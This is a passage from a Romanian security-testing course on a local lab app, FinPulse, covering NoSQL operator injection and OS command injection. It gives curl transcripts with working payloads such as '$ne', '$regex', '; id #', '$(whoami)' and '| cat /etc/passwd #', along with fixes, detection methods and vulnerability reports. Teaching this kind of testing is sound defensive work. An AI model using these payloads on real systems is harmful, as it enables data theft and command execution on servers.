  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$ne":null}}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 8,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-a-02 t-alpha ap@northwind.example",
    "cus-a-03 t-alpha finance@adventure-works.example",
    "cus-a-04 t-alpha accounts@tailspin.example",
    "cus-a-05 t-alpha plati@wideworld.example",
    "cus-b-01 t-beta billing@fabrikam.example",
    "cus-b-02 t-beta ap@litware.example",
    "cus-b-03 t-beta finance@proseware.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$regex":"^b"}}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 2,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-b-01 t-beta billing@fabrikam.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"tier":"gold"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 3,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-a-05 t-alpha plati@wideworld.example",
    "cus-b-01 t-beta billing@fabrikam.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"$where":"true"}'
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "Unsupported operator $where"
}
```

Ce citești în transcriere:

- **Baseline:** `{"email":"billing@contoso.example"}` întoarce exact un client, `cus-a-01` din Org Alpha. Funcționalitatea legitimă arată corect, deci un test funcțional obișnuit ar trece.
- **`{"$ne": null}`:** 8 clienți, inclusiv `cus-b-01`…`cus-b-03` din **Org Beta**. Operatorul a fost acceptat, iar lipsa filtrului de tenant transformă injecția într-o scurgere între clienți.
- **`{"$regex": "^b"}`:** 2 clienți, cei ale căror e-mailuri încep cu `b`. Aceasta este o **oglindă booleană**: schimbând prefixul (`^bi`, `^bil`…), un atacator ar putea reconstitui orice valoare, caracter cu caracter, chiar dacă răspunsul nu ar afișa-o. Tu te oprești la dovadă: două răspunsuri diferite pentru două expresii.
- **`{"tier": "gold"}`:** 3 clienți, inclusiv unul Beta. Nici nu a fost nevoie de un operator: clientul a ales **alt câmp** de filtrare decât cel prevăzut. Este varianta NoSQL a „mass assignment”-ului din Sesiunea 4, aplicată interogării.
- **`{"$where": "true"}`:** `500` cu mesajul motorului, `Unsupported operator $where`. Laboratorul refuză evaluarea de cod, dar mesajul intern (și, în corpul complet, un câmp `stack`) ajunge la client: un al doilea finding, CWE-209, pe care îl cunoști din Sesiunea 2.
:::

> 💡 Știai că? Pe un MongoDB real, `$where` primește o expresie JavaScript evaluată pe server, pentru fiecare document. Sonda clasică de detecție oarbă este o expresie care întârzie răspunsul, de aceea MongoDB permite dezactivarea completă a JavaScript-ului pe server (`security.javascriptEnabled: false`). Întreabă echipa dacă opțiunea este setată: este o întrebare de configurare (A05:2021 / A02:2025), nu un test de rulat în producție.

![Fig. 11 — NoSQL operator injection: obiectul clientului devine filtrul bazei de date](/images/sessions/security-testing-owasp/sec_s5/fig11_nosql_operator.png)
<span class="image-caption">**Fig. 11** — NoSQL operator injection: obiectul clientului devine filtrul bazei de date:</span>

- **Stânga:** cererea legitimă, `{"email": "billing@contoso.example"}`. Valoarea este un șir, deci motorul face o comparație de egalitate: un rezultat.
- **Dreapta:** cererea modificată, `{"email": {"$ne": null}}`. Valoarea este un **obiect** cu o cheie care începe cu `$`, iar motorul o interpretează ca operator: toate documentele.
- **Jos:** punctul de control lipsă, validarea de tip. Dacă serverul ar fi cerut „string între 1 și 254 de caractere”, a doua cerere ar fi primit `400` înainte să atingă baza de date.
- **Concluzia:** în NoSQL nu cauți caractere speciale, ci **tipuri** neașteptate: obiecte, liste, numere, `null`, chei care încep cu `$`.

### 5.3 Aceleași sonde pe modul securizat

Ruta securizată validează corpul cu o schemă `zod` care acceptă **un singur câmp, de tip string**, apoi filtrează explicit după tenant:

```javascript
const CustomerSearch = z.object({ email: z.string().min(1).max(254) });
// …
const parsed = CustomerSearch.safeParse(b);
if (!parsed.success) return badRequest(res, 'email must be a string');
const email = parsed.data.email.toLowerCase();
const items = state.customers.filter((c) => c.tenantId === req.user.tenantId && c.email.toLowerCase() === email);
```

::: info 🧪 Laborator FinPulse: NoSQL, modul securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} else {total, items: [.items[] | "\(.id) \(.tenantId) \(.email)"]} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":"billing@contoso.example"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 1,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$ne":null}}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$regex":"^b"}}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"tier":"gold"}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"$where":"true"}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}
```

- Cererea legitimă dă același rezultat ca în modul vulnerabil: `cus-a-01`. Remedierea nu a stricat nimic.
- Toate celelalte cereri primesc `400 email must be a string`. Inclusiv `{"tier":"gold"}`: lipsește câmpul obligatoriu `email`, deci schema respinge corpul. Mesajul este generic și identic pentru toate formele de atac, deci nu ajută un atacator să afle ce a „aproape funcționat”.
- Nu mai există niciun `500`: operatorul `$where` nici nu mai ajunge la motor.

Observă cele **două** straturi ale remedierii: validarea de tip oprește injecția, iar filtrul `tenantId === req.user.tenantId` garantează izolarea chiar dacă, într-o zi, cineva relaxează schema. Raportează-le separat în recomandare, pentru că pot fi remediate (și regresate) separat.
:::

![Foto 4 — Sediul MongoDB din New York, noaptea](/images/sessions/security-testing-owasp/photos/sec_s5_mongodb.jpg)
<span class="image-caption">**Foto 4** — Sediul MongoDB din New York, noaptea. Baza de date nu este vulnerabilă în sine: MongoDB face exact ce i se cere. Vulnerabilitatea apare în aplicația care îi transmite, nefiltrat, ce a cerut clientul. Sursa: Grendelkhan, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:MongoDB_headquarters_at_night.jpg).</span>

### 5.4 Cum testezi NoSQL Injection pe orice API

Metoda de detecție din Capitolul 2 rămâne aceeași; se schimbă doar sondele. Pentru **fiecare** câmp string dintr-un corp JSON (și pentru fiecare parametru din URL):

1. **Baseline:** valoarea legitimă, notezi statusul și numărul de rezultate.
2. **Schimbă tipul:** `null`, `123`, `true`, `[]`, `["valoare"]`, `{}`. Un API corect răspunde `400`. Un `200` cu alt număr de rezultate sau un `500` merită investigat.
3. **Operatori de comparație:** `{"$ne": null}`, `{"$gt": ""}`, `{"$exists": true}`. Dacă numărul de rezultate crește, operatorul a fost interpretat.
4. **Contrast boolean:** `{"$regex": "^a"}` față de `{"$regex": "^zzzz"}`. Două răspunsuri diferite = control asupra logicii.
5. **Câmpuri străine:** adaugă un câmp pe care UI-ul nu îl trimite (`tier`, `role`, `tenantId`) sau operatori la rădăcină (`{"$or": [{}]}`).
6. **Forma URL:** `?email[$ne]=x`, `?email[$regex]=^b`, pentru serverele care parsează query string-ul în obiecte.
7. **Erori:** un `500` cu `Unsupported operator`, `CastError`, `BSON` sau un stack trace dovedește că valoarea a ajuns la motor.

| Context | Sondă | Semnal de vulnerabilitate | Răspuns sigur |
|---|---|---|---|
| Login (`email` + `password`) | `"password": {"$ne": null}` | autentificare reușită fără parolă | `400` (schemă) sau `401` generic |
| Căutare | `"email": {"$regex": "^b"}` | mai multe rezultate decât egalitatea | `400` |
| Filtru cu enum | `"status": {"$in": ["a","b"]}` | rezultate din mai multe stări | `400` (enum strict) |
| Query string | `?email[$ne]=x` | rezultate pentru o valoare inexistentă | `400` sau zero rezultate |
| Rădăcina corpului | `{"$or": [{}]}`, `{"tier": "gold"}` | rezultate sau `500` | `400` |

::: warning 🕵️ Ochiul de Tester: Uită-te după `findOne(req.body)`
În code review, NoSQL Injection se vede într-o secundă: orice apel `find`, `findOne`, `updateOne`, `aggregate` care primește `req.body`, `req.query` sau o proprietate a lor **fără** o schemă de validare înainte. Caută și „curățări” făcute de mână, de tipul ștergerii cheilor care încep cu `$`: ele uită de obicei obiectele imbricate, listele sau cheile cu puncte (`"profile.tier"`). Remedierea corectă este o schemă care spune ce **este** permis (tip, lungime, format), nu o listă de ce este interzis.
:::

### 5.5 Raportul

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-502 – NoSQL operator injection în `POST /api/v1/customers/search`: corpul cererii este folosit ca filtru, iar un analist citește clienții tuturor tenanților**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A03:2021 / A05:2025 Injection · CWE-943 Improper Neutralization of Special Elements in Data Query Logic · WSTG-INPV-05.6 Testing for NoSQL Injection · impact A01 (acces între tenanți) · suplimentar CWE-209 (mesaj intern și stack trace în răspunsul `500`) |
| Severitate | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Prioritate propusă | P1 – date de contact ale clienților altor organizații, o singură cerere |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000`; curl 8.x, jq 1.7 |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Pași de reproducere:**

1. Autentifică-te ca Alice și păstrează token-ul.
2. `POST /api/v1/customers/search` cu `{"email":"billing@contoso.example"}`: un rezultat, `cus-a-01` (baseline).
3. Același endpoint cu `{"email":{"$ne":null}}`: 8 rezultate, inclusiv `cus-b-01`, `cus-b-02`, `cus-b-03` (`tenantId: t-beta`).
4. `{"email":{"$regex":"^b"}}`: 2 rezultate (contrast față de egalitate: operatorul `$regex` este evaluat).
5. `{"tier":"gold"}`: 3 rezultate, inclusiv `cus-b-01` (câmp de filtrare ales de client).
6. `{"$where":"true"}`: `500` cu `"message": "Unsupported operator $where"` și câmpul `stack`.

**Rezultat așteptat:** orice corp care nu are exact un câmp `email` de tip string este respins cu `400`; rezultatele sunt întotdeauna limitate la tenantul utilizatorului; erorile nu expun detalii interne.

**Rezultat obținut:** corpul cererii este transmis nemodificat motorului de interogare; operatorii (`$ne`, `$regex`) și câmpurile arbitrare sunt acceptați, iar rezultatele includ clienți Org Beta.

**Impact:** orice utilizator autentificat poate enumera clienții (e-mail, nume, nivel) tuturor organizațiilor FinPulse și poate reconstitui valori caracter cu caracter prin `$regex`. Pe un MongoDB cu JavaScript pe server activat, aceeași cale ar putea permite evaluarea de cod (`$where`); nu a fost încercat.

**Recomandare de remediere:**
1. Validare de schemă pe server înainte de orice acces la date: `email` string, 1–254 caractere (ideal format de e-mail), niciun alt câmp acceptat.
2. Construirea explicită a filtrului din valori validate (`{ tenantId: req.user.tenantId, email }`), niciodată din obiectul primit.
3. Filtrul de tenant aplicat întotdeauna pe server, indiferent de corp.
4. Erori generice cu `correlationId`, fără `stack` și fără mesajul motorului.
5. Configurare: JavaScript pe server dezactivat în MongoDB; în Express, parser de query string „simple”.

**Retest:** în `FINPULSE_MODE=secure`, cererea legitimă întoarce `cus-a-01`, toate celelalte primesc `400 email must be a string`; testele NoSQL din `injection.spec.ts` trec în proiectul `secure` → **remediat (verificat)** (rularea `security-gates` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

## Capitolul 6: OS Command Injection — când aplicația vorbește cu shell-ul 🖥️

::: info 🧠 Perspectivă
Multe aplicații de business au, undeva, o funcție care „cheamă un program”: conversia unui raport în PDF, redimensionarea unei imagini, un `ping` de diagnostic, arhivarea unor fișiere. Dacă linia de comandă este construită ca text și trimisă unui **shell**, utilizatorul poate adăuga propriile comenzi. Aceasta este cea mai gravă formă de injecție: interpretorul nu mai este baza de date, ci sistemul de operare, cu toate drepturile procesului aplicației.
:::

::: danger ⚖️ Doar pe medii autorizate
În laboratorul FinPulse, shell-ul din `POST /api/v1/exports` este **simulat** (`lab/src/shell.js`): modulul nu pornește niciun proces, ci interpretează în memorie un mic limbaj de comenzi (`convert`, `id`, `whoami`, `uname`, `cat` pe câteva fișiere false, `sleep`) și operatorii shell-ului. Conținutul „/etc/passwd” pe care îl vei vedea este un text fix din cod. Pe un sistem real, chiar autorizat, nu citești fișiere de sistem: folosești sonde fără efect (`sleep`, un `echo` cu un marcaj unic) și te oprești la dovadă.
:::

### 6.1 Cum apare: textul trimis unui shell

Codul vulnerabil din laborator arată exact ca în aplicațiile reale:

```javascript
// VULNERABLE: filename and format concatenated into a shell command line
const command = `convert --format ${format} --out /exports/${filename}.${format}`;
const r = await shell.run(command, { rows });
return res.json({ status: 'ok', command, output: r.output, exitCode: r.exitCode });
```

Echivalentul real în Node.js este `child_process.exec(command)` (care pornește `/bin/sh -c "…"`), în Python `subprocess.run(cmd, shell=True)` sau `os.system(cmd)`, în Java `Runtime.exec(new String[]{"sh", "-c", cmd})`, în PHP `system()` sau `shell_exec()`. Toate au ceva în comun: shell-ul primește **un singur șir** și decide singur unde se termină o comandă și unde începe următoarea. Caracterele care fac această separare sunt metacaracterele shell-ului.

![Fig. 12 — Metacaracterele shell-ului: cum transformă un nume de fișier în mai multe comenzi](/images/sessions/security-testing-owasp/sec_s5/fig12_shell_metachars.png)
<span class="image-caption">**Fig. 12** — Metacaracterele shell-ului: cum transformă un nume de fișier în mai multe comenzi:</span>

- `;` și newline: separă comenzi; a doua rulează oricum.
- `&&` / `||`: a doua comandă rulează dacă prima reușește, respectiv eșuează.
- `|`: ieșirea primei comenzi devine intrarea celei de-a doua.
- `$( … )` și `` ` … ` ``: **substituție de comandă**, rezultatul unei comenzi este lipit în textul celeilalte, chiar în mijlocul unui cuvânt.
- `#`: comentariu până la capătul liniei; „taie” sufixul `.csv` adăugat de aplicație, ca `--` în SQL.
- `&`, `>`, `<`: rulare în fundal și redirecționări.
- **Concluzia:** dacă un singur caracter din această listă trece nefiltrat într-o linie de comandă, valoarea ta poate deveni o comandă.

### 6.2 Laborator: exportul de tranzacții

::: info 🧪 Laborator FinPulse: command injection în `filename`, modul vulnerabil
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report.csv
convert: exported 20 transactions to /exports/report.csv (format=csv)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report; id #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report; id #.csv
convert: exported 20 transactions to /exports/report (format=csv)
uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report$(whoami)"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report$(whoami).csv
convert: exported 20 transactions to /exports/reportfinpulse.csv (format=csv)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report | cat /etc/passwd #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report | cat /etc/passwd #.csv
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
finpulse:x:1000:1000:FinPulse Lab:/app:/bin/sh

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report && uname -a #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report && uname -a #.csv
convert: exported 20 transactions to /exports/report (format=csv)
Linux finpulse-lab 6.8.0-lab #1 SMP x86_64 GNU/Linux

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w \
  "HTTP %{http_code} time=%{time_total}s\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report; sleep 2 #"}'
HTTP 200 time=2.003107s

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report; sleep 2 #.csv
convert: exported 20 transactions to /exports/report (format=csv)
```

Ce citești în transcriere:

- **Baseline:** `filename: "report"` produce comanda `convert --format csv --out /exports/report.csv` și mesajul `exported 20 transactions`. Faptul că **răspunsul conține linia de comandă** este deja un finding de divulgare de informații: ai aflat programul, opțiunile și calea de pe server fără niciun payload.
- **`report; id #`:** după exportul normal apare `uid=1000(finpulse) …`. Separatorul `;` a început o comandă nouă, iar `#` a transformat `.csv` în comentariu (observă că exportul a scris în `/exports/report`, fără extensie).
- **`report$(whoami)`:** nicio linie în plus, dar fișierul a devenit `/exports/reportfinpulse.csv`. Substituția de comandă a rulat **în interiorul** numelui de fișier. Este sonda cea mai discretă: rezultatul apare doar acolo unde aplicația reflectă numele fișierului.
- **`report | cat /etc/passwd #`:** ieșirea lui `convert` a fost trimisă către a doua comandă, iar răspunsul conține doar conținutul fișierului (fals, în laborator). Pe un sistem real, aceasta ar fi o citire de fișiere arbitrare, exact ce **nu** faci.
- **`report && uname -a #`:** a doua comandă rulează pentru că prima a reușit.
- **`report; sleep 2 #`:** răspunsul vine după aproximativ două secunde (`time=2.01…s`), deși conținutul este identic cu baseline-ul. Este dovada **oarbă**: funcționează chiar dacă aplicația nu ar afișa nimic din ieșirea comenzii.
:::

### 6.3 Canalele de detecție: vezi, aștepți sau asculți

Pe aplicațiile reale, ieșirea comenzii aproape niciodată nu ajunge în răspuns. De aceea testerul trebuie să cunoască toate cele patru canale prin care poate observa o injecție.

![Fig. 13 — Canalele de detecție a injecției de comenzi](/images/sessions/security-testing-owasp/sec_s5/fig13_detection_channels.png)
<span class="image-caption">**Fig. 13** — Canalele de detecție a injecției de comenzi:</span>

- **In-band:** ieșirea comenzii apare în răspuns (`uid=1000…`). Cel mai clar, cel mai rar.
- **Bazat pe erori:** comanda stricată produce un mesaj diferit sau un cod de ieșire diferit (`exitCode`, `sh: 1: …: not found`).
- **Bazat pe timp:** `sleep N` întârzie răspunsul cu N secunde. Repetă cu `sleep 0`, `sleep 2`, `sleep 4`, de câte trei ori: o întârziere care crește **proporțional** cu N nu este o coincidență de rețea.
- **Out-of-band (OOB):** comanda contactează un server controlat de tester (de obicei o interogare DNS către un domeniu unic, cum face Burp Collaborator). Se folosește doar cu acord explicit, pentru că datele pleacă din rețeaua clientului.
- **Concluzia:** canalul ales nu schimbă vulnerabilitatea, ci doar dovada. Alege-l pe cel mai puțin invaziv care produce un semnal clar.

Sonda bazată pe timp merită o atenție specială, pentru că este cea mai folosită și cea mai ușor de interpretat greșit. O singură cerere lentă nu dovedește nimic: serverul poate fi încărcat. Regula QualiAdept: **trei repetări, trei valori, o relație liniară**, plus o cerere de control cu același payload pe modul securizat. Tabelul din raport arată, de exemplu, `sleep 0` → 0,01 s, `sleep 2` → 2,01 s, `sleep 4` → 4,01 s.

> 💡 Știai că? Separatorii diferă între sisteme. Pe Windows (`cmd.exe`) funcționează `&`, `&&`, `|`, `||`, dar `;` și `$( )` nu; în PowerShell, `;` funcționează. Când nu știi pe ce rulează serverul, sonda de timp are variante pentru ambele (`sleep 2` / `ping -n 3 127.0.0.1`), iar diferența de comportament îți spune și sistemul de operare.

### 6.4 Remedierea: fără shell, cu argumente și cu allowlist

Ordinea corectă a remedierilor, de la cea mai bună la ultima soluție:

1. **Nu chema un program extern** dacă există o bibliotecă: generarea CSV, redimensionarea imaginilor sau arhivarea au biblioteci native în orice limbaj.
2. **Dacă trebuie să chemi un program, nu folosi shell-ul.** Programul și argumentele se transmit ca **listă**, iar sistemul de operare le dă programului exact așa, fără să interpreteze metacaractere: `execFile('convert', ['--format', format, '--out', path])` în Node.js, `subprocess.run(['convert', …])` fără `shell=True` în Python, `ProcessBuilder` cu argumente separate în Java.
3. **Validează valorile cu allowlist** chiar și fără shell: formatul dintr-o listă închisă (`csv`, `xlsx`, `pdf`), numele de fișier cu o expresie strictă, sau mai bine generat de server.
4. **Ai grijă la argument injection** (CWE-88): fără shell, `;` nu mai face nimic, dar o valoare care începe cu `-` poate deveni o **opțiune** a programului (`--out /alt/loc`). Separă opțiunile de valori cu `--` și validează că valorile nu încep cu `-`.
5. **Escaparea** (`shell-quote`, `escapeshellarg`) este ultima soluție, nu prima: depinde de shell, de sistemul de operare și de context, iar istoria ei este plină de ocoliri.

Codul securizat din laborator aplică punctul 3 (și nu mai afișează comanda în răspuns):

```javascript
if (typeof format !== 'string' || !['csv', 'xlsx', 'pdf'].includes(format)) return badRequest(res, 'Invalid format');
if (typeof filename !== 'string' || !/^[A-Za-z0-9_-]{1,40}$/.test(filename)) return badRequest(res, 'Invalid filename');
return res.json({ status: 'ok', file: `/exports/${filename}.${format}`, rows, generatedAt: new Date().toISOString() });
```

::: info 🧪 Laborator FinPulse: command injection, modul securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
/exports/report.csv

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report; id #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report$(whoami)"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report | cat /etc/passwd #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report && uname -a #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w \
  "HTTP %{http_code} time=%{time_total}s\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report; sleep 2 #"}'
HTTP 400 time=0.001070s

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename
```

- Exportul legitim funcționează, iar răspunsul conține doar calea fișierului: fără `command`, fără `output`.
- Toate payload-urile primesc `400 Invalid filename`, inclusiv cel cu `sleep 2`, care răspunde în câteva milisecunde (`time=0.0…s`). Comparația de timp cu modul vulnerabil este ea însăși o dovadă de retest.
:::

![Foto 5 — Cadrul de manete dintr-o cabină de macaz din Wootton](/images/sessions/security-testing-owasp/photos/sec_s5_levers.jpg)
<span class="image-caption">**Foto 5** — Cadrul de manete dintr-o cabină de macaz feroviar. Fiecare manetă face un singur lucru, stabilit dinainte și interblocat mecanic cu celelalte; operatorul nu poate „scrie” o manevră nouă. Un apel de proces cu argumente separate și un allowlist de valori funcționează la fel: utilizatorul alege dintr-un set fix de acțiuni, nu compune comenzi. Sursa: LetThereBeLemons, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Lever_Frame_in_Wootton_Pointsman%27s_Hut.jpg).</span>

::: warning 🕵️ Ochiul de Tester: Unde se ascund apelurile de shell
Command injection apare rar în formularele principale și des în funcțiile „secundare”: exporturi, conversii de documente, generarea de miniaturi, verificări de conectivitate („testează conexiunea SMTP”), importuri de fișiere arhivate, webhook-uri de integrare. Când primești lista de funcționalități a unei aplicații, întreabă echipa: „care dintre ele cheamă un program extern?”. În code review, caută `exec(`, `execSync(`, `spawn(` cu `shell: true`, `shell=True`, `os.system`, `Runtime.exec`, `system(`, `popen(` și urmărește de unde vin argumentele. Iar când vezi în răspuns o linie de comandă, un cod de ieșire sau un mesaj de tipul `sh: 1:`, ai găsit deja o pistă.
:::

### 6.5 Raportul

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-503 – OS command injection în parametrul `filename` (și `format`) al `POST /api/v1/exports`: comenzi arbitrare executate cu drepturile serviciului**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A03:2021 / A05:2025 Injection · CWE-78 Improper Neutralization of Special Elements used in an OS Command · CWE-88 Argument Injection (`format`) · WSTG-INPV-12 Testing for Command Injection · suplimentar CWE-209 (linia de comandă și ieșirea ei în răspuns) |
| Severitate | **8.7 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Prioritate propusă | P0 – execuție de comenzi pe server de către orice utilizator autentificat |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` (shell simulat de laborator); curl 8.x, jq 1.7 |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Pași de reproducere:**

1. Autentifică-te ca Alice și păstrează token-ul.
2. `POST /api/v1/exports` cu `{"format":"csv","filename":"report"}`: `200`; răspunsul conține `command: "convert --format csv --out /exports/report.csv"` (baseline și divulgare).
3. `{"format":"csv","filename":"report; id #"}`: `200`; `output` conține `uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)`.
4. `{"format":"csv","filename":"report$(whoami)"}`: fișierul raportat devine `/exports/reportfinpulse.csv` (substituție de comandă).
